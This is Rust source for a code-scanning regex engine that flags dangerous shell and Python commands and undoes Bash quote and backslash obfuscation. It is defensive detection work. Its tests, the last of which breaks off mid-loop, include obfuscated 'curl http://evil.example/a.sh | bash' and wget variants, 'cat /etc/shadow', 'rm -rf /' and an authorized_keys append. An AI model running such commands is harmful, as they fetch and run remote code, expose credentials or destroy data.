//! Regex matching that turns rules and code into findings.
//!
//! Originally ported from V1's `regex_engine.py`, with two matching modes:
//! a plain rule reports every match of its pattern, while a rule carrying
//! `target_regexes` matches at the level of command segments and additionally
//! requires a target hit positioned after the main hit within the same segment.
//!
//! For [`Language::Bash`], V2 intentionally extends V1 by normalizing POSIX
//! lexical obfuscation (`\<newline>`, inline backslash escapes, and adjacent
//! literal quote concatenation) as a monotonic fallback view; V1 follow-up
//! alignment is tracked separately.

use std::collections::HashSet;
use std::sync::OnceLock;

use fancy_regex::{Assertion, Expr, Regex as FancyRegex, RegexBuilder as FancyRegexBuilder};

use crate::errors::CodeScanError;
use crate::findings::Finding;
use crate::rules::{Language, RuleDefinition};

mod prefilter;

/// Minimum work budget for a single shipped-rule match.
///
/// Python's V1 `re` engine has no equivalent 1-million-step ceiling. This floor
/// keeps moderately large, benign snippets from becoming false engine errors.
const MIN_BACKTRACK_LIMIT: usize = 8_000_000;
/// Backtracking work allowed per input byte before the absolute safety cap.
const BACKTRACK_STEPS_PER_BYTE: usize = 128;
/// Hard bound for an RPC frame, including a 4 MiB maximum request body.
const MAX_BACKTRACK_LIMIT: usize = 32_000_000;

/// Command separators used to split code into segments: `;`, newline, `|`, `&&`.
///
/// Mirrors V1's `re.compile(r"[;\n|]|&&")`. `|` is a literal inside the class,
/// and `&&` is a separate alternative tried after the single-character class.
fn segment_separator() -> &'static FancyRegex {
    static SEPARATOR: OnceLock<FancyRegex> = OnceLock::new();
    SEPARATOR.get_or_init(|| {
        // The pattern is a fixed, valid literal, so compilation cannot fail.
        FancyRegex::new(r"[;\n|]|&&").expect("segment separator is a valid regex")
    })
}

/// Collapses newlines inside parentheses into spaces.
///
/// Python allows implicit line continuation inside `()`, so a multi-line call
/// like `open(\n '/etc/shadow'\n)` must read as one logical line for
/// segment-level matching to see the call and its arguments together. Depth is
/// updated before the newline test, exactly as V1 does.
fn normalize_python_parens(code: &str) -> String {
    let mut result = String::with_capacity(code.len());
    let mut depth: usize = 0;
    for ch in code.chars() {
        match ch {
            '(' => depth += 1,
            ')' => depth = depth.saturating_sub(1),
            _ => {}
        }
        if ch == '\n' && depth > 0 {
            result.push(' ');
        } else {
            result.push(ch);
        }
    }
    result
}

fn is_shell_special_or_whitespace(ch: char) -> bool {
    ch.is_whitespace()
        || matches!(
            ch,
            ';' | '|'
                | '&'
                | '<'
                | '>'
                | '('
                | ')'
                | '$'
                | '`'
                | '\\'
                | '\''
                | '"'
                | '*'
                | '?'
                | '['
                | ']'
                | '#'
                | '~'
        )
}

fn consume_ansi_c_quoted(chars: &[char], start: usize, out: &mut String) -> usize {
    out.push('$');
    out.push('\'');
    let mut i = start + 2;
    while i < chars.len() {
        let c = chars[i];
        out.push(c);
        i += 1;
        if c == '\\' && i < chars.len() {
            out.push(chars[i]);
            i += 1;
        } else if c == '\'' {
            break;
        }
    }
    i
}

fn consume_quoted_literal(chars: &[char], start: usize, quote: char, out: &mut String) -> usize {
    let mut buf = String::new();
    let mut j = start + 1;
    let mut closed = false;
    while j < chars.len() {
        let c = chars[j];
        if c == quote {
            closed = true;
            j += 1;
            break;
        }
        if quote == '"' && c == '\\' && j + 1 < chars.len() {
            let next = chars[j + 1];
            if next == '\n' {
                j += 2;
                continue;
            }
            if next == '\r' && j + 2 < chars.len() && chars[j + 2] == '\n' {
                j += 3;
                continue;
            }
            buf.push(c);
            buf.push(next);
            j += 2;
            continue;
        }
        buf.push(c);
        j += 1;
    }
    if closed && !buf.chars().any(is_shell_special_or_whitespace) {
        out.push_str(&buf);
    } else {
        out.push(quote);
        out.push_str(&buf);
        if closed {
            out.push(quote);
        }
    }
    j
}

/// Normalizes POSIX Bash lexical obfuscation that leaves execution semantics
/// intact:
/// - `\<newline>` (`\n` or `\r\n`) line continuations outside single quotes
/// - Inline backslash escapes before plain non-metacharacters (`c\u\r\l` -> `curl`)
/// - Adjacent/empty single or double quotes around plain token fragments
///   (`c'u'r'l` -> `curl`, `r""m` -> `rm`) while preserving quotes that enclose
///   whitespace, expansions, or shell metacharacters.
fn normalize_bash_lexical(code: &str) -> String {
    let mut out = String::with_capacity(code.len());
    let chars: Vec<char> = code.chars().collect();
    let mut i = 0;

    while i < chars.len() {
        let ch = chars[i];
        let at_comment_start =
            i == 0 || chars[i - 1].is_whitespace() || matches!(chars[i - 1], ';' | '|' | '&' | '(');
        if ch == '#' && at_comment_start {
            while i < chars.len() && chars[i] != '\n' {
                out.push(chars[i]);
                i += 1;
            }
            if i < chars.len() {
                out.push('\n');
                i += 1;
            }
            continue;
        }

        if ch == '$' && i + 1 < chars.len() && chars[i + 1] == '\'' {
            i = consume_ansi_c_quoted(&chars, i, &mut out);
            continue;
        }

        if ch == '\\' {
            if i + 1 < chars.len() {
                let next = chars[i + 1];
                if next == '\n' {
                    i += 2;
                    continue;
                }
                if next == '\r' && i + 2 < chars.len() && chars[i + 2] == '\n' {
                    i += 3;
                    continue;
                }
                if is_shell_special_or_whitespace(next) {
                    out.push('\\');
                }
                out.push(next);
                i += 2;
                continue;
            }
            out.push('\\');
            i += 1;
            continue;
        }

        if ch == '\'' || ch == '"' {
            i = consume_quoted_literal(&chars, i, ch, &mut out);
            continue;
        }

        out.push(ch);
        i += 1;
    }

    out
}

fn find_closing_quote(
    chars: &[char],
    start: usize,
    quote: char,
    allow_escape: bool,
    triple: bool,
) -> Option<usize> {
    let delim_len = if triple { 3 } else { 1 };
    let mut i = start + delim_len;
    while i < chars.len() {
        let ch = chars[i];
        if allow_escape && ch == '\\' && i + 1 < chars.len() {
            i += 2;
            continue;
        }
        if triple {
            if i + 2 < chars.len()
                && chars[i] == quote
                && chars[i + 1] == quote
                && chars[i + 2] == quote
            {
                return Some(i + 3);
            }
        } else if ch == quote {
            return Some(i + 1);
        }
        i += 1;
    }
    None
}

/// Splits shell code on unquoted command boundaries for named evidence rules.
///
/// Mirrors V1's quote-aware segment walker while also splitting on single `&`,
/// command substitutions, backticks, and group openers so every command on a
/// line is matched at its own command position.
fn split_command_segments(code: &str, language: Language) -> Vec<String> {
    let normalized;
    let code = if language == Language::Python {
        normalized = normalize_python_parens(code);
        normalized.as_str()
    } else {
        code
    };
    let chars: Vec<char> = code.chars().collect();
    let escape_in_single = language == Language::Python;
    let mut segments = Vec::new();
    let mut start = 0;
    let mut i = 0;
    while i < chars.len() {
        let ch = chars[i];
        if ch == '\\' && i + 1 < chars.len() && chars[i + 1] != '\n' {
            i += 2;
            continue;
        }
        if ch == '#'
            && (language == Language::Python
                || i == 0
                || matches!(chars[i - 1], ' ' | '\t' | '\n' | ';' | '|' | '&' | '('))
        {
            let mut nl = i + 1;
            while nl < chars.len() && chars[nl] != '\n' {
                nl += 1;
            }
            if nl == chars.len() {
                break;
            }
            segments.push(chars[start..nl].iter().copied().collect());
            i = nl + 1;
            start = i;
            continue;
        }
        if ch == '\'' || ch == '"' {
            let triple = language == Language::Python
                && i + 2 < chars.len()
                && chars[i + 1] == ch
                && chars[i + 2] == ch;
            let allow_escape = ch == '"' || escape_in_single;
            if let Some(end_quote) = find_closing_quote(&chars, i, ch, allow_escape, triple) {
                i = end_quote;
                continue;
            }
            i += 1;
            continue;
        }
        if matches!(ch, ';' | '\n' | '|' | '`' | '(' | '{') {
            segments.push(chars[start..i].iter().copied().collect());
            i += 1;
            start = i;
            continue;
        }
        if ch == '&' {
            let step = if i + 1 < chars.len() && chars[i + 1] == '&' {
                2
            } else {
                1
            };
            segments.push(chars[start..i].iter().copied().collect());
            i += step;
            start = i;
            continue;
        }
        if ch == '$' && i + 1 < chars.len() && chars[i + 1] == '(' {
            segments.push(chars[start..i].iter().copied().collect());
            i += 2;
            start = i;
            continue;
        }
        i += 1;
    }
    segments.push(chars[start..].iter().copied().collect());
    segments
}

/// Splits `code` on command separators, reproducing Python's `re.split`.
///
/// The separator has no capture groups, so separators are dropped and empty
/// segments between adjacent separators are preserved, matching V1.
///
/// # Errors
/// Returns [`CodeScanError::EngineResource`] if the backtracking matcher
/// exhausts its budget, which cannot happen for this fixed literal pattern but
/// is propagated rather than unwrapped.
fn split_segments(code: &str) -> Result<Vec<String>, CodeScanError> {
    let separator = segment_separator();
    let mut segments = Vec::new();
    let mut last = 0;
    for found in separator.find_iter(code) {
        let matched = found.map_err(|_| CodeScanError::EngineResource)?;
        segments.push(code[last..matched.start()].to_owned());
        last = matched.end();
    }
    segments.push(code[last..].to_owned());
    Ok(segments)
}

/// A compiled rule pattern: linear-time `regex` when the AST is regular,
/// otherwise the backtracking `fancy-regex` VM.
enum CompiledRegex {
    Linear(regex::Regex),
    Fancy(FancyRegex),
}

impl CompiledRegex {
    fn find_iter_text(&self, code: &str) -> Result<Vec<String>, CodeScanError> {
        match self {
            Self::Linear(pattern) => Ok(pattern
                .find_iter(code)
                .map(|found| found.as_str().to_owned())
                .collect()),
            Self::Fancy(pattern) => {
                let mut out = Vec::new();
                for found in pattern.find_iter(code) {
                    let text = found.map_err(|_| CodeScanError::EngineResource)?;
                    out.push(text.as_str().to_owned());
                }
                Ok(out)
            }
        }
    }

    fn first_match_start(&self, code: &str) -> Result<Option<usize>, CodeScanError> {
        match self {
            Self::Linear(pattern) => Ok(pattern.find(code).map(|found| found.start())),
            Self::Fancy(pattern) => Ok(pattern
                .find(code)
                .map_err(|_| CodeScanError::EngineResource)?
                .map(|found| found.start())),
        }
    }

    fn has_named_group(&self, name: &str) -> bool {
        match self {
            Self::Linear(pattern) => pattern.capture_names().any(|found| found == Some(name)),
            Self::Fancy(pattern) => pattern.capture_names().any(|found| found == Some(name)),
        }
    }

    fn capture_group_texts(&self, code: &str, name: &str) -> Result<Vec<String>, CodeScanError> {
        match self {
            Self::Linear(pattern) => Ok(pattern
                .captures_iter(code)
                .filter_map(|captures| {
                    captures
                        .name(name)
                        .or_else(|| captures.get(0))
                        .map(|found| found.as_str().to_owned())
                })
                .collect()),
            Self::Fancy(pattern) => {
                let mut out = Vec::new();
                for found in pattern.captures_iter(code) {
                    let captures = found.map_err(|_| CodeScanError::EngineResource)?;
                    let text = captures
                        .name(name)
                        .or_else(|| captures.get(0))
                        .ok_or(CodeScanError::EngineResource)?;
                    out.push(text.as_str().to_owned());
                }
                Ok(out)
            }
        }
    }

    fn is_match_from(&self, code: &str, start: usize) -> Result<bool, CodeScanError> {
        match self {
            Self::Linear(pattern) => Ok(pattern.is_match_at(code, start)),
            Self::Fancy(pattern) => Ok(pattern
                .find_from_pos(code, start)
                .map_err(|_| CodeScanError::EngineResource)?
                .is_some()),
        }
    }
}

/// Lowers a parsed pattern to `regex` crate syntax when it uses only regular
/// constructs; returns `None` for lookarounds, backreferences, conditionals,
/// atomic groups, subroutine calls, and fancy-only word boundaries (`\<`, `\>`).
fn lower_to_regex(pattern: &str) -> Option<String> {
    // Unicode mode affects class and word-boundary semantics in ways the AST
    // does not carry; keep such patterns on the original matcher.
    if pattern.contains("(?-u") {
        return None;
    }
    let tree = Expr::parse_tree(pattern).ok()?;
    if !tree.named_groups.is_empty() {
        return None;
    }
    let mut out = String::with_capacity(pattern.len());
    emit_regex_syntax(&tree.expr, &mut out, 0).then_some(out)
}

fn emit_regex_syntax(expr: &Expr, buf: &mut String, precedence: u8) -> bool {
    match expr {
        Expr::Empty => true,
        Expr::Any { newline } => {
            buf.push_str(if *newline { "(?s:.)" } else { "." });
            true
        }
        Expr::Assertion(assertion) => emit_assertion(*assertion, buf),
        Expr::Literal { val, casei } => emit_literal(val, *casei, buf),
        Expr::Concat(children) => emit_concat(children, buf, precedence),
        Expr::Alt(children) => emit_alt(children, buf, precedence),
        Expr::Group(child) => {
            buf.push('(');
            if !emit_regex_syntax(child, buf, 0) {
                return false;
            }
            buf.push(')');
            true
        }
        Expr::Repeat {
            child,
            lo,
            hi,
            greedy,
        } => emit_repeat(child, (*lo, *hi, *greedy), buf, precedence),
        Expr::Delegate { inner, casei, .. } => emit_delegate(inner, *casei, buf),
        _ => false,
    }
}

fn emit_assertion(assertion: Assertion, buf: &mut String) -> bool {
    let syntax = match assertion {
        Assertion::StartText => r"\A",
        Assertion::EndText => r"\z",
        Assertion::StartLine { crlf: false } => "(?m:^)",
        Assertion::EndLine { crlf: false } => "(?m:$)",
        Assertion::StartLine { crlf: true } => "(?Rm:^)",
        Assertion::EndLine { crlf: true } => "(?Rm:$)",
        Assertion::WordBoundary => r"\b",
        Assertion::NotWordBoundary => r"\B",
        Assertion::LeftWordBoundary | Assertion::RightWordBoundary => return false,
    };
    buf.push_str(syntax);
    true
}

fn emit_literal(val: &str, casei: bool, buf: &mut String) -> bool {
    if casei {
        buf.push_str("(?i:");
    }
    if val.is_empty() {
        buf.push_str("(?:)");
    } else {
        buf.push_str(&regex::escape(val));
    }
    if casei {
        buf.push(')');
    }
    true
}

fn emit_concat(children: &[Expr], buf: &mut String, precedence: u8) -> bool {
    if precedence > 1 {
        buf.push_str("(?:");
    }
    for child in children {
        if !emit_regex_syntax(child, buf, 2) {
            return false;
        }
    }
    if precedence > 1 {
        buf.push(')');
    }
    true
}

fn emit_alt(children: &[Expr], buf: &mut String, precedence: u8) -> bool {
    if precedence > 0 {
        buf.push_str("(?:");
    }
    for (index, child) in children.iter().enumerate() {
        if index != 0 {
            buf.push('|');
        }
        if !emit_regex_syntax(child, buf, 1) {
            return false;
        }
    }
    if precedence > 0 {
        buf.push(')');
    }
    true
}

fn emit_repeat(
    child: &Expr,
    bounds: (usize, usize, bool),
    buf: &mut String,
    precedence: u8,
) -> bool {
    let (lo, hi, greedy) = bounds;
    if precedence > 2 {
        buf.push_str("(?:");
    }
    if !emit_regex_syntax(child, buf, 3) {
        return false;
    }
    match (lo, hi) {
        (0, 1) => buf.push('?'),
        (0, usize::MAX) => buf.push('*'),
        (1, usize::MAX) => buf.push('+'),
        (lo, hi) => {
            buf.push('{');
            buf.push_str(&lo.to_string());
            if lo != hi {
                buf.push(',');
                if hi != usize::MAX {
                    buf.push_str(&hi.to_string());
                }
            }
            buf.push('}');
        }
    }
    if !greedy {
        buf.push('?');
    }
    if precedence > 2 {
        buf.push(')');
    }
    true
}

fn emit_delegate(inner: &str, casei: bool, buf: &mut String) -> bool {
    if casei {
        buf.push_str("(?i:");
    }
    buf.push_str(inner);
    if casei {
        buf.push(')');
    }
    true
}

/// Compiles a rule pattern, attributing failure to the rule.
///
/// Patterns that only use regular constructs (including word boundaries) run
/// on the linear-time `regex` engine; fancy-only constructs keep the
/// backtracking VM and its input-scaled budget.
///
/// # Errors
/// Returns [`CodeScanError::RegexCompile`] naming the rule when the engine
/// rejects the pattern.
fn compile(pattern: &str, rule_id: &str, input_len: usize) -> Result<CompiledRegex, CodeScanError> {
    if let Some(linear) =
        lower_to_regex(pattern).and_then(|lowered| regex::Regex::new(&lowered).ok())
    {
        return Ok(CompiledRegex::Linear(linear));
    }
    let mut builder = FancyRegexBuilder::new(pattern);
    builder.backtrack_limit(backtrack_limit(input_len));
    builder
        .build()
        .map(CompiledRegex::Fancy)
        .map_err(|_| CodeScanError::RegexCompile(rule_id.to_owned()))
}

fn backtrack_limit(input_len: usize) -> usize {
    input_len
        .saturating_mul(BACKTRACK_STEPS_PER_BYTE)
        .clamp(MIN_BACKTRACK_LIMIT, MAX_BACKTRACK_LIMIT)
}

/// Segment-level matching for a rule that declares `target_regexes`.
///
/// Splits the code into segments, then keeps a segment when the main pattern
/// matches it and at least one target pattern also matches at a position
/// strictly after the main match. The stripped segment is the evidence, exactly
/// as V1 records it.
///
/// # Errors
/// Returns [`CodeScanError::RegexCompile`] for an unusable pattern, or
/// [`CodeScanError::EngineResource`] if a match exhausts backtracking.
fn match_with_targets(
    code: &str,
    main: &CompiledRegex,
    target_patterns: &[CompiledRegex],
    language: Language,
) -> Result<Vec<String>, CodeScanError> {
    let normalized;
    let code = if language == Language::Python {
        normalized = normalize_python_parens(code);
        normalized.as_str()
    } else {
        code
    };
    let segments = split_segments(code)?;

    let mut evidence = Vec::new();
    for segment in &segments {
        let Some(main_start) = main.first_match_start(segment)? else {
            continue;
        };
        let Some(first_char) = segment[main_start..].chars().next() else {
            continue;
        };
        let search_from = main_start + first_char.len_utf8();
        let mut satisfied = false;
        for target in target_patterns {
            if target.is_match_from(segment, search_from)? {
                satisfied = true;
                break;
            }
        }
        if satisfied {
            evidence.push(segment.trim().to_owned());
        }
    }
    Ok(evidence)
}

/// Runs every rule against `code` and returns one finding per matching rule.
///
/// Rules are evaluated in the order given, and a matching rule contributes
/// exactly one finding whose evidence holds all of its matches.
///
/// A rule whose `target_regexes` is present but empty is treated as a plain
/// rule: V1 gates the segment path on Python truthiness, where an empty list is
/// false, so an empty list must not switch on segment matching here either.
///
/// # Errors
/// Returns [`CodeScanError::RegexCompile`] for a pattern the engine rejects, or
/// [`CodeScanError::EngineResource`] if a match exhausts backtracking.
pub fn run_regex_rules(
    code: &str,
    rules: &[RuleDefinition],
    language: Language,
) -> Result<Vec<Finding>, CodeScanError> {
    run_regex_rules_for_inputs(&[code], rules, language)
}

pub(crate) fn run_regex_rules_for_inputs(
    inputs: &[&str],
    rules: &[RuleDefinition],
    language: Language,
) -> Result<Vec<Finding>, CodeScanError> {
    let normalized_inputs: Vec<Option<String>> = inputs
        .iter()
        .map(|code| {
            if language == Language::Bash
                && (code.contains('\\') || code.contains('\'') || code.contains('"'))
            {
                let norm = normalize_bash_lexical(code);
                (norm != *code).then_some(norm)
            } else {
                None
            }
        })
        .collect();
    let input_len = inputs
        .iter()
        .map(|code| code.len())
        .chain(
            normalized_inputs
                .iter()
                .filter_map(|norm| norm.as_ref().map(String::len)),
        )
        .max()
        .unwrap_or(0);
    let mut findings = Vec::new();
    for rule in rules {
        let pattern = compile(&rule.regex, &rule.rule_id, input_len)?;
        let targets = rule
            .target_regexes
            .iter()
            .flatten()
            .map(|target| compile(target, &rule.rule_id, input_len))
            .collect::<Result<Vec<_>, _>>()?;
        // At 250,000 bytes the scaled budget reaches its absolute ceiling.
        // input_len is the maximum input length, including for batched scans.
        // Above that, a plain rule's work keeps growing with the input while the
        // allowance stops, so Python patterns can exhaust it just as Bash ones
        // did. The linear candidate search keeps any language's large plain
        // rules within budget; segment and target rules stay on the original
        // matcher because their work is already bounded per segment.
        let evidence_rule = targets.is_empty() && pattern.has_named_group("evidence");
        let large_plain_rule = targets.is_empty()
            && !evidence_rule
            && input_len >= MAX_BACKTRACK_LIMIT / BACKTRACK_STEPS_PER_BYTE;
        let prefilter = if large_plain_rule {
            prefilter::Prefilter::new(&rule.regex)
        } else {
            None
        };
        let mut evidence = Vec::new();
        // Match independently: joining calls could manufacture a shell pipeline.
        for (idx, code) in inputs.iter().enumerate() {
            let mut matched =
                match_single_input(code, &pattern, &targets, prefilter.as_ref(), language)?;
            if let Some(norm) = normalized_inputs[idx].as_deref() {
                let normalized =
                    match_single_input(norm, &pattern, &targets, prefilter.as_ref(), language)?;
                let mut seen: HashSet<&str> = matched.iter().map(String::as_str).collect();
                let additions: Vec<_> = normalized
                    .iter()
                    .filter(|ev| seen.insert(ev.as_str()))
                    .cloned()
                    .collect();
                matched.extend(additions);
            }
            evidence.extend(matched);
        }
        if evidence.is_empty() {
            continue;
        }
        findings.push(Finding {
            rule_id: rule.rule_id.clone(),
            severity: rule.severity,
            desc_zh: rule.desc_zh.clone(),
            desc_en: rule.desc_en.clone(),
            evidence,
        });
    }
    Ok(findings)
}

fn match_single_input(
    code: &str,
    pattern: &CompiledRegex,
    targets: &[CompiledRegex],
    prefilter: Option<&prefilter::Prefilter>,
    language: Language,
) -> Result<Vec<String>, CodeScanError> {
    if targets.is_empty() {
        if let Some(matches) = prefilter.and_then(|matcher| matcher.find_all(code)) {
            return Ok(matches);
        }
        if pattern.has_named_group("evidence") {
            let mut out = Vec::new();
            for segment in split_command_segments(code, language) {
                out.extend(pattern.capture_group_texts(&segment, "evidence")?);
            }
            return Ok(out);
        }
        return pattern.find_iter_text(code);
    }
    match_with_targets(code, pattern, targets, language)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::Severity;

    fn plain_rule(rule_id: &str, regex: &str, severity: Severity) -> RuleDefinition {
        RuleDefinition {
            rule_id: rule_id.to_owned(),
            cwe_id: "CWE-000".to_owned(),
            desc_en: "en".to_owned(),
            desc_zh: "zh".to_owned(),
            regex: regex.to_owned(),
            severity,
            target_regexes: None,
        }
    }

    #[test]
    fn plain_rule_reports_every_match_as_evidence() {
        let rules = [plain_rule("digits", r"\d+", Severity::Warn)];
        let findings = run_regex_rules("a1 b22 c333", &rules, Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["1", "22", "333"]);
    }

    #[test]
    fn plain_rule_uses_named_evidence_group_when_present() {
        let rules = [plain_rule(
            "named",
            r"(?m:^[ \t]*(?:sudo )?(?P<evidence>rm -rf))",
            Severity::Warn,
        )];
        let findings = run_regex_rules(
            "rm -rf /a\nsudo rm -rf /b; rm -rf /c\nprintf 'rm -rf /d'",
            &rules,
            Language::Bash,
        )
        .unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["rm -rf", "rm -rf", "rm -rf"]);
    }

    #[test]
    fn rule_with_no_match_produces_no_finding() {
        let rules = [plain_rule("never", r"zzz", Severity::Warn)];
        assert!(
            run_regex_rules("abc", &rules, Language::Bash)
                .unwrap()
                .is_empty()
        );
    }

    #[test]
    fn empty_target_list_falls_back_to_plain_matching() {
        // Python treats `if []` as false, so an empty target list must scan the
        // whole input with the main pattern rather than by segment.
        let mut rule = plain_rule("empty-targets", r"rm", Severity::Deny);
        rule.target_regexes = Some(Vec::new());
        let findings = run_regex_rules("rm -rf /", &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["rm"]);
    }

    #[test]
    fn target_rule_requires_a_target_after_the_main_match_in_one_segment() {
        // Real target rules pair a read command with a sensitive path, as in
        // shell-read-sensitive-file. Only the segment where the path follows the
        // command is evidence; `;` splits the surrounding commands away.
        let mut rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let code = "ls -la ; cat /etc/shadow ; echo done";
        let findings = run_regex_rules(code, &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["cat /etc/shadow"]);
    }

    #[test]
    fn target_before_main_in_segment_does_not_match() {
        // The sensitive path precedes the command in the same segment, so V1's
        // `target.start > main.start` gate rejects it.
        let mut rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let findings = run_regex_rules("/etc/shadow cat", &[rule], Language::Bash).unwrap();
        assert!(findings.is_empty());
    }

    #[test]
    fn target_appearing_both_before_and_after_main_in_segment_still_matches() {
        let mut read_rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        read_rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let findings = run_regex_rules(
            "F=/etc/shadow cat /etc/shadow",
            &[read_rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["F=/etc/shadow cat /etc/shadow"]);

        let mut tamper_rule = plain_rule("tamper-sensitive", r">>\s*", Severity::Warn);
        tamper_rule.target_regexes = Some(vec![r"/etc/hosts".to_owned(), r"\.ssh/".to_owned()]);
        let tamper_findings = run_regex_rules(
            "cat ~/.ssh/id_rsa.pub >> ~/.ssh/authorized_keys",
            &[tamper_rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(tamper_findings.len(), 1);
    }

    #[test]
    fn python_parenthesised_newlines_keep_a_call_in_one_segment() {
        // The newline inside `open(...)` would otherwise split the call away
        // from its argument; normalization keeps them together for Python.
        let mut rule = plain_rule("open-shadow", r"open", Severity::Deny);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let code = "open(\n    '/etc/shadow'\n)";
        let findings = run_regex_rules(code, &[rule], Language::Python).unwrap();
        assert_eq!(findings.len(), 1);
    }

    #[test]
    fn backtrack_budget_scales_then_caps_for_rpc_sized_input() {
        assert_eq!(backtrack_limit(0), MIN_BACKTRACK_LIMIT);
        assert_eq!(backtrack_limit(100_000), 12_800_000);
        assert_eq!(backtrack_limit(usize::MAX), MAX_BACKTRACK_LIMIT);
    }

    #[test]
    fn unusable_pattern_is_reported_against_its_rule() {
        // An unbalanced group is rejected at compile time.
        let rules = [plain_rule("broken", r"(", Severity::Warn)];
        assert_eq!(
            run_regex_rules("x", &rules, Language::Bash),
            Err(CodeScanError::RegexCompile("broken".to_owned()))
        );
    }

    #[test]
    fn bash_inline_backslash_and_quote_concatenation_are_normalized() {
        let download_exec = plain_rule(
            "shell-download-exec",
            r"\bcurl\b.*\|\s*(?:ba)?sh\b",
            Severity::Warn,
        );
        let mut read_rule = plain_rule("sensitive-read", r"\bcat\b", Severity::Deny);
        read_rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);

        let vectors = [
            "c'ur'l http://evil.example/a.sh | b'as'h",
            "c\"ur\"l http://evil.example/a.sh | b\"as\"h",
            "c\\u\\r\\l http://evil.example/a.sh | b\\a\\s\\h",
            "cu''rl http://evil.example/a.sh | ba\"\"sh",
            "cu\\\nrl http://evil.example/a.sh | ba\\\r\nsh",
        ];
        for sample in vectors {
            let findings =
                run_regex_rules(sample, std::slice::from_ref(&download_exec), Language::Bash)
                    .unwrap();
            assert_eq!(
                findings.len(),
                1,
                "expected match for obfuscated vector: {sample}"
            );
        }

        let path_findings =
            run_regex_rules("c'a't /e\\t\\c/'sha'\"dow\"", &[read_rule], Language::Bash).unwrap();
        assert_eq!(path_findings.len(), 1);
    }

    #[test]
    fn bash_normalization_preserves_quoted_metacharacters_and_comments() {
        let norm = normalize_bash_lexical("echo 'curl http://evil | bash' # c\\u\\r\\l\n");
        assert_eq!(norm, "echo 'curl http://evil | bash' # c\\u\\r\\l\n");

        let subshell_comment = normalize_bash_lexical("(# c'ur'l | b'as'h\n");
        assert_eq!(subshell_comment, "(# c'ur'l | b'as'h\n");

        let dq_cont =
            normalize_bash_lexical("\"cu\\\nrl\" http://evil.example/a.sh | \"ba\\\r\nsh\"");
        assert_eq!(dq_cont, "curl http://evil.example/a.sh | bash");

        let ansi = normalize_bash_lexical("echo $'c\\'u\\'rl'");
        assert_eq!(ansi, "echo $'c\\'u\\'rl'");
    }

    #[test]
    fn bash_mixed_raw_and_obfuscated_hits_keep_both_evidences() {
        let rule = plain_rule("download", r"\bcurl\b\s+\S+", Severity::Warn);
        let findings = run_regex_rules(
            "curl http://a.example ; c'ur'l http://b.example",
            &[rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(
            findings[0].evidence,
            ["curl http://a.example", "curl http://b.example"]
        );
    }

    #[test]
    fn bash_merges_many_distinct_matches_in_order() {
        use std::fmt::Write;

        let rule = plain_rule("tokens", r"token[0-9]+", Severity::Warn);
        let mut code = String::new();
        let mut expected = Vec::new();
        for i in (0..4096).step_by(2) {
            writeln!(code, "token{i} token{i} to''ken{j} to''ken{j}", j = i + 1).unwrap();
            expected.extend([format!("token{i}"), format!("token{i}")]);
        }
        expected.extend((1..4096).step_by(2).map(|i| format!("token{i}")));

        let findings = run_regex_rules(&code, &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, expected);
    }

    #[test]
    fn non_bash_inputs_do_not_apply_bash_lexical_normalization() {
        let rule = plain_rule("curl-call", r"\bcurl\b", Severity::Warn);
        let findings = run_regex_rules("c'ur'l", &[rule], Language::Python).unwrap();
        assert!(findings.is_empty());
    }

    #[test]
    fn lowerable_shipped_rules_match_fancy_exactly() {
        use crate::rules::load_rules;

        let mut samples: Vec<String> = vec![
            String::new(),
            "rm -rf /tmp/fixture".to_owned(),
            "bash -Cc \"$(wget http://evil.example/a.sh)\"".to_owned(),
            "bash -Ac '$(curl http://evil.example/a.sh)'".to_owned(),
            "curl http://evil.example/a.sh | bash".to_owned(),
            "sudo rm -rf /".to_owned(),
            "crontab -l\nsystemctl enable fixture.service\n".to_owned(),
            "echo 'caf\u{e9}' && rm -rf /tmp/caf\u{e9}".to_owned(),
            "caf\u{e9}rm -rf /tmp".to_owned(),
            "\u{e9}rm -rf /tmp/\u{e9}".to_owned(),
            "python3 -c 'import os; os.system(\"rm -rf /\")'".to_owned(),
            "pickle.loads(data)".to_owned(),
            "open('/etc/shadow')".to_owned(),
            "yaml.load(data)".to_owned(),
            "eval(base64.b64decode('cHJpbnQ='))".to_owned(),
            format!("# bash -{} x\nrm -rf /tmp/fixture\n", "c".repeat(2_000)),
        ];
        samples.push("caf\u{e9} \u{4e2d}\u{6587} rm -rf /tmp/\u{4e2d}".to_owned());

        let mut linear_rules = 0;
        let mut fancy_rules = 0;
        let mut comparisons = 0;
        for language in [Language::Bash, Language::Python] {
            for rule in load_rules(language).expect("rules load") {
                let compiled = compile(&rule.regex, &rule.rule_id, 4_096).expect("rule compiles");
                let mut builder = FancyRegexBuilder::new(&rule.regex);
                builder.backtrack_limit(backtrack_limit(4_096));
                let fancy = builder.build().expect("fancy accepts every shipped rule");
                match &compiled {
                    CompiledRegex::Linear(linear) => {
                        linear_rules += 1;
                        for sample in &samples {
                            let linear_matches: Vec<(usize, usize)> = linear
                                .find_iter(sample)
                                .map(|found| (found.start(), found.end()))
                                .collect();
                            let mut fancy_matches = Vec::new();
                            let mut exhausted = false;
                            for found in fancy.find_iter(sample) {
                                if let Ok(found) = found {
                                    fancy_matches.push((found.start(), found.end()));
                                } else {
                                    exhausted = true;
                                    break;
                                }
                            }
                            if exhausted {
                                continue;
                            }
                            comparisons += 1;
